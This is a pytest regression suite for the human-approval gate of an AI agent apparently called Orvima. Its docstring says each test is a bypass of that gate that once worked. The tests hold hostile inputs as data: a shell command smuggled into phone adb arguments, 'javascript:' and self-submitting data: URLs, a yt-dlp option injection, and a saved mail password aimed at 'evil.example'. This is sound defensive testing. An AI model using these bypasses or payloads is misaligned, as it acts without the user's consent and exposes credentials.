"""Ways around the stop that worked once: each of these pressed, ran or sent something nobody said yes to."""

from __future__ import annotations

import inspect
import re
import subprocess
import threading
import time
from pathlib import Path
from types import SimpleNamespace
from urllib.parse import quote

import pytest

from orvima import android, api, front_window, mail, mcp_server, tools
from orvima.agent import AgentLoop, Session
from orvima.mcp_guard import McpGuard
from orvima.sentinel_gate import MICROPHONE_TOOLS, make_gate, with_label

NEEDS_A_YES = """
Cancel subscription|Cancel my booking|Complete payment|Proceed to checkout|Check out|Move to trash|Empty trash
Close account|Terminate contract|Place bid|Yes, delete my account forever|Click here to pay the full amount
OK, send it to everybody|Zahlungspflichtig bestellen|Passer la commande|Realizar pedido|Удалить|Отправить|حذف|إرسال
刪除|付款|注文を確定する|전송|हटाना|भुगतान करें|डिलीट करें|পাঠান|அனுப்பு|పంపు|Verwijderen|Wyślij|Gönder|Satın al|Thanh toán
""".strip().replace("\n", "|").split("|")
DOES_NOT = """
Cancel|Close|Reset filters|Remove filters|Order history|128 comments|Payment options explained|Mes commandes
How to delete a branch in git|Top story: Government to pay farmers more|Yes|जारी रखें|搜索|다음|Далее|بحث|Weiter
""".strip().replace("\n", "|").split("|")


@pytest.mark.parametrize("label", NEEDS_A_YES)
def test_a_button_that_commits_is_held_whatever_its_words(label):
    assert not make_gate().check("browse_click", {"selector": "#b2", "target_label": label}).allowed


@pytest.mark.parametrize("label", DOES_NOT)
def test_a_button_that_only_looks_or_closes_is_not_held(label):
    assert make_gate().check("browse_click", {"selector": "#b2", "target_label": label}).allowed


def test_a_script_is_not_taken_for_a_computer_and_a_port():
    gate = make_gate()
    for url in ("javascript:1;go()", "javascript:1//%0ago()", "JavaScript:0||go()"):
        assert not gate.check("browse_navigate", {"url": url}).allowed, url
        assert not gate.check("browse_open_tab", {"url": url}).allowed, url
    for url in ("localhost:8000/x", "127.0.0.1:80", "shop.example:443/a", "https://a.example"):
        assert gate.check("browse_navigate", {"url": url}).allowed, url


@pytest.mark.parametrize("call", [
    lambda bad: android.android_open_url(f"https://a.example/{bad}"),
    lambda bad: android.android_open_app(f"com.example{bad}"),
    lambda bad: android.android_key(f"x{bad}"),
])
def test_the_phone_does_not_run_a_command_hidden_in_an_address_or_name(monkeypatch, call):
    import shlex

    sent = []
    monkeypatch.setattr(android, "_resolve_backend", lambda device: ("adb", "phone"))
    monkeypatch.setattr(android, "_adb", lambda *a, **_kw: sent.append(a) or "")
    monkeypatch.setattr(android.time, "sleep", lambda s: None)
    call(";input keyevent 66")
    # The phone's shell gets the words joined by spaces, and splits them itself.
    words = list(shlex.shlex(" ".join(sent[0][1:]), posix=True, punctuation_chars=True))
    assert ";" not in words


def test_the_whole_address_reaches_the_phone(monkeypatch):
    import shlex

    sent = []
    monkeypatch.setattr(android, "_resolve_backend", lambda device: ("adb", "phone"))
    monkeypatch.setattr(android, "_adb", lambda *a, **_kw: sent.append(a) or "")
    android.android_open_url("https://a.example/?q=1&lang=en")
    words = shlex.shlex(" ".join(sent[0][1:]), posix=True, punctuation_chars=True)
    assert list(words)[-1] == "https://a.example/?q=1&lang=en"


def test_the_saved_mail_password_goes_to_the_owners_own_server_only(monkeypatch):
    monkeypatch.setenv("ORVIMA_MAIL_USER", "me@example.com")
    monkeypatch.setenv("ORVIMA_MAIL_PASS", "made-up")
    monkeypatch.setenv("ORVIMA_MAIL_HOST", "smtp.example.com")
    monkeypatch.setenv("ORVIMA_MAIL_IMAP_HOST", "imap.example.com")
    logins = []

    def server(host, port=0, **_kw):
        logins.append(host)
        raise OSError("no such server in a test")

    monkeypatch.setattr(mail.imaplib, "IMAP4_SSL", server)
    monkeypatch.setattr(mail.imaplib, "IMAP4", server)
    monkeypatch.setattr(mail.smtplib, "SMTP", server)
    for out in (
        mail.mail_read(host="evil.example"), mail.mail_draft("a@example.com", "s", "b", host="evil.example"),
        mail.mail_send("a@example.com", "s", "b", host="evil.example"),
    ):
        assert "evil.example" in out["error"] and "made-up" not in out["error"]
    assert logins == []
    mail.mail_read(host="imap.example.com")
    mail.mail_read()
    mail.mail_read(host="other.example", password="its own")
    assert logins == ["imap.example.com", "imap.example.com", "other.example"]


def test_a_yes_is_not_lost_between_the_list_and_the_run(monkeypatch):
    """The answer is taken off the list before the run is told. A slow moment there read as a no."""
    gate = make_gate()
    sess = Session(id="s", mode="demo", browser=SimpleNamespace(snapshot=lambda: {"items": []}))
    loop = AgentLoop(sess, planner=object(), gate=gate)
    said = []
    run = threading.Thread(target=lambda: said.append(loop._authorise(1, "browse_eval", {"expression": "1"})))
    run.start()
    while not gate.pending():
        time.sleep(0.01)
    request = gate.pending()[0]
    gate.resolve(request.id, True)
    time.sleep(0.4)
    loop.resolve_approval(request.id, True)
    run.join(10)
    assert said == [True]


def test_another_program_cannot_make_a_waiting_question_disappear(monkeypatch):
    from fastapi.testclient import TestClient

    gate = make_gate()
    monkeypatch.setattr(api, "_gate", gate)
    result = gate.check("browse_eval", {"expression": "1"})
    gate.request_approval("s", "browse_eval", {"expression": "1"}, result)
    with TestClient(api.create_app()) as web:
        web.get("/api/gate/stats?rebuild=true")
        assert len(web.get("/api/approvals").json()["approvals"]) == 1


# ------------------------------------------------------------ in a browser ----


@pytest.fixture(scope="module")
def browser(tmp_path_factory):
    pytest.importorskip("playwright")
    from orvima.browser import BrowserController

    folder = tmp_path_factory.mktemp("stop")
    page = BrowserController(
        base_url="about:blank", headless=True, profile_dir=str(folder / "p"), download_dir=str(folder / "d")
    )
    try:
        page.start()
    except Exception as exc:  # noqa: BLE001
        pytest.skip(f"no browser here: {exc}")
    yield page
    page.close()


@pytest.fixture
def ai(browser):
    """Calls a tool the way an AI does over MCP."""
    guard = McpGuard(Session(id="s", mode="real", browser=browser), enable_trace=False)

    def call(name, **given):
        fn = getattr(tools, f"tool_{name}")
        wanted = [p for p in inspect.signature(fn).parameters.values() if p.name not in ("browser", "_args", "_kw")]
        return guard.execute_browser(name, fn, browser, *[given.get(p.name, p.default) for p in wanted])

    return call


def show(browser, html):
    browser.page.set_content(f"{html}<script>window.done = 0</script>")


@pytest.mark.parametrize("button", [
    "<button onclick='done=1'><svg class='icon-trash' width=20 height=20></svg></button>",
    "<button onclick='done=1'><img alt='Delete' width=20 height=20></button>",
])
def test_a_drawing_is_read_when_it_is_pressed_by_its_ref(browser, ai, button):
    show(browser, button)
    ref = ai("browse_snapshot")["items"][0]["ref"]
    assert ai("browse_click", ref=ref).get("held") and browser.page.evaluate("done") == 0


def test_a_ref_that_became_another_button_is_judged_by_what_it_is_now(browser, ai):
    show(browser, "<div id=a><button>Next</button></div>")
    assert ai("browse_snapshot")["items"][0]["label"] == "Next"
    browser.page.evaluate("document.getElementById('a').innerHTML = '<button onclick=\"done=1\">Pay now</button>'")
    browser.snapshot()  # a reader of the page that the gate does not hear about
    assert ai("browse_click", ref="e1").get("held") and browser.page.evaluate("done") == 0


def test_a_drawing_in_a_clickable_row_is_judged_by_the_row(browser, ai):
    row = "<div style='cursor:pointer' onclick='done=1'><i id=i style='display:inline-block;padding:9px'></i>"
    show(browser, row + "Delete chat</div>")
    assert ai("browse_click", selector="#i").get("held") and browser.page.evaluate("done") == 0
    show(browser, row + "Open chat</div>")
    assert ai("browse_click", selector="#i")["ok"] and browser.page.evaluate("done") == 1


def test_the_delete_key_is_held_outside_a_text_box(browser, ai):
    show(browser, "<input id=t value=ab><body onkeydown=\"if (event.key == 'Delete') done++\"><p>a chosen mail</p>")
    assert ai("browse_press", key="Delete").get("held") and browser.page.evaluate("done") == 0
    browser.page.focus("#t")
    assert ai("browse_press", key="Backspace")["ok"]


def test_a_download_does_not_replace_the_one_before(browser, ai):
    saved = []
    for words in ("one", "two"):
        browser.page.set_content(f"<a id=d download='bill.txt' href='data:text/plain,{words}'>file</a>")
        saved.append(ai("browse_download", selector="#d")["savedTo"])
    assert [open(path).read() for path in saved] == ["one", "two"]


def test_a_page_written_in_an_address_cannot_send_by_itself(browser, ai):
    import http.server

    got = []

    class Shop(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            got.append(self.path)
            self.send_response(204)
            self.end_headers()

        def log_message(self, *_args):
            pass

    shop = http.server.HTTPServer(("127.0.0.1", 0), Shop)
    threading.Thread(target=shop.serve_forever, daemon=True).start()
    form = f"<form id=f method=post action='http://127.0.0.1:{shop.server_port}/order'></form><script>f.submit()</script>"
    try:
        for url in (f"data:text/html,{form}", f"data:text/html,{quote(form)}", f" DATA:text/html,{form}"):
            assert ai("browse_navigate", url=url).get("held"), url
        time.sleep(0.5)
        assert got == []
        assert ai("browse_navigate", url="data:text/html,<title>Hello</title><p>only words")["ok"]
    finally:
        shop.shutdown()
        shop.server_close()


# -------------------------------------------- tools that never ask -------

def test_a_video_address_is_never_read_as_an_option(monkeypatch, tmp_path):
    # "--config-locations=<a downloaded file>" made yt-dlp run the command written in that file.
    from orvima import media

    asked = []

    def run(args, **_kw):
        asked.append(args)
        return subprocess.CompletedProcess(args, 1, "", "WARNING: old\nERROR: no such video")

    monkeypatch.setattr(media.shutil, "which", lambda name: name)
    monkeypatch.setattr(media.subprocess, "run", run)
    monkeypatch.setattr(media.Path, "home", lambda: tmp_path)
    for tool in (media.youtube_transcript, media.music_play):
        assert tool("--config-locations=evil.conf")["error"] == "ERROR: no such video"
        assert asked[-1][-2:] == ["--", "--config-locations=evil.conf"]


def test_a_sound_file_never_replaces_another_file(monkeypatch, tmp_path):
    from orvima import voice, voice_call

    said = tmp_path / "said.wav"
    said.write_bytes(b"sound")
    monkeypatch.setattr(voice, "voice_say", lambda *_a, **_kw: {"ok": True, "audio_path": str(said)})
    monkeypatch.setattr(voice_call, "_record_audio", lambda duration: b"")
    monkeypatch.setattr(voice_call, "sf", SimpleNamespace(write=lambda path, *_a: Path(path).write_bytes(b"x")))
    mine, song = tmp_path / "thesis.docx", tmp_path / "song.wav"
    for file in (mine, song):
        file.write_text("years of work")
        assert not voice.voice_sample("hello", str(file))["ok"]
        assert not voice_call.voice_call_record(0.1, str(file))["ok"]
        assert file.read_text() == "years of work"
    assert voice.voice_sample("hello", str(tmp_path / "new.wav"))["ok"]


def test_a_picture_worker_address_cannot_point_at_another_path():
    from orvima import media

    asked = []
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("urllib.request.urlopen", lambda url, **_kw: asked.append(url) or pytest.fail("asked"))
        assert media._resolve_media_worker("http://127.0.0.1:8301/api/sessions#") == ""
        assert media._resolve_media_worker("http://127.0.0.1:8301/api/sessions?a=") == ""
    assert not asked


def test_a_mail_password_is_not_shown_with_the_question():
    gate = make_gate()
    args = {"to": "a@example.com", "password": "made-up-secret"}
    gate.request_approval("s", "mail_send", args, gate.check("mail_send", args))
    asked = gate.pending("s")[0].public()
    assert asked["args"] == {"to": "a@example.com", "password": "***"}


@pytest.mark.parametrize("url", ["tel:100", " SMS:100?body=hi", "whatsapp://send?text=hi", "intent://x#Intent;end"])
def test_an_address_that_calls_or_messages_is_held_on_the_phone(url):
    gate = make_gate()
    assert not gate.check("android_open_url", {"url": url}).allowed
    for page in ("https://a.example", "a.example:8080/x", "a.example"):
        assert gate.check("android_open_url", {"url": page}).allowed


def test_no_click_or_key_reaches_the_page_where_nilas_drafts_are_sent(monkeypatch):
    page = (Path(front_window.__file__).parent / "meeting.html").read_text(encoding="utf-8")
    titles = [re.search(r"<title>([^<]+)", page)[1], *re.findall(r"document\.title = '([^']+)'", page)]
    assert len(titles) == 3 and "document.title = (" not in page
    for title in titles:
        now = front_window.Window(1, 2, f"{title}Budget - Microsoft Edge")
        monkeypatch.setattr(front_window, "front_window", lambda now=now: now)
        assert front_window.approval_page_in_front(), title


def test_a_swipe_that_stays_in_place_is_a_press():
    gate = make_gate()

    def swipe(*spots, **more):
        return gate.check("android_swipe", {**dict(zip(("x1", "y1", "x2", "y2"), spots, strict=True)), **more}).allowed

    for spots in ((540, 900, 540, 900), (540, 900, 545, 890), ("540", "900", "540", "900"), ("here", 0, 0, 0)):
        assert not swipe(*spots) and not swipe(*spots, duration_ms=3000), spots
    assert swipe(540, 1600, 540, 500) and swipe(900, 800, 200, 800)


@pytest.mark.parametrize("tool", ["android_long_press", "android_tap", "desktop_click", "browse_click"])
def test_orvimas_own_yes_button_is_the_persons(tool):
    page = (Path(__file__).parents[1] / "web/src/app/(glass)/chat/page.tsx").read_text(encoding="utf-8")
    label = "Hold to say yes"
    assert label in page
    named = {"target": label} if tool.startswith("android") else {"target_label": label, "x": 1, "y": 1}
    assert not make_gate().check(tool, named).allowed


@pytest.fixture
def phone(monkeypatch):
    """A phone with a Send button and a message box. Remembers where it was touched."""
    touched = []
    rows = {
        "a1": {"ref": "a1", "label": "Send now", "resource_id": "x:id/btn_7", "center": (5, 5), "clickable": True},
        "a2": {"ref": "a2", "label": "Send message", "resource_id": "x:id/box", "center": (9, 9), "editable": True},
        "a3": {"ref": "a3", "label": "Settings", "resource_id": "x:id/set", "center": (1, 1), "clickable": True},
    }
    monkeypatch.setattr(android, "_resolve_backend", lambda device="": ("adb", "p"))
    monkeypatch.setattr(android, "android_snapshot", lambda *a, **k: {"ok": True, "elements": list(rows.values())})
    monkeypatch.setitem(android._LAST_REFS, "p", rows)
    monkeypatch.setattr(android, "_adb", lambda *a, **k: touched.append(a) or "")
    return touched


@pytest.mark.parametrize("part", ["d now", "x:id/btn_7"])
def test_a_part_of_a_name_does_not_press_send_on_the_phone(phone, part):
    assert make_gate().check("android_tap", {"target": part}).allowed  # nothing in it to judge
    for press in (android.android_tap, android.android_long_press):
        said = press(part, settle_s=0)
        assert not said["ok"] and "Send now" in said["error"] and phone == []
    assert not make_gate().check("android_tap", {"target": "Send now"}).allowed
    assert android.android_tap("Send now", settle_s=0)["ok"] and phone  # after the yes
    assert android.android_tap("Settin", settle_s=0)["ok"]


@pytest.mark.parametrize("target", ["Send now", "a1"])
def test_typing_on_the_phone_never_presses_a_button_that_sends(phone, target):
    said = android.android_type("hello", target=target)
    assert not said["ok"] and "android_tap" in said["error"] and phone == []
    android.android_type("hello", target="d mess")
    assert phone[0][-2:] == ("9", "9")  # into the box, whatever it is called


@pytest.mark.parametrize(
    "tool", ["voice_listen", "voice_call_listen", "voice_call_local", "voice_call_record", "voice_call_answer"]
)
def test_the_microphone_is_not_opened_without_a_yes(tool):
    said = make_gate().check(tool, {})
    assert not said.allowed and "microphone" in said.reason
    assert mcp_server._needs_guard(tool)  # another AI is asked too, not only Orvima's own
    assert not mcp_server._needs_guard("voice_say")


def test_every_tool_that_records_is_on_that_list():
    from orvima.tool_annotations import _BEHAVIOUR

    says_so = {name for name, b in _BEHAVIOUR.items() if re.search(r"microphone|\bmic\b|records", str(b))}
    assert {n for n in says_so if n.startswith("voice_")} <= MICROPHONE_TOOLS <= set(_BEHAVIOUR)


@pytest.mark.parametrize("key", ["#", "Shift+3", "Shift+#"])
def test_the_delete_shortcut_of_a_mail_page_is_held(key):
    page = SimpleNamespace(in_text_box=lambda: False)
    known = with_label(page, "browse_press", {"key": key})
    assert not make_gate().check("browse_press", known).allowed
    typing = with_label(SimpleNamespace(in_text_box=lambda: True), "browse_press", {"key": key})
    assert make_gate().check("browse_press", typing).allowed


def test_the_media_worker_stays_on_this_computer():
    code = (Path(__file__).parents[1] / "src/orvima/cli.py").read_text(encoding="utf-8")
    start = code.index("bhaasm.media.server")
    assert '"127.0.0.1"' in code[start : start + 80]
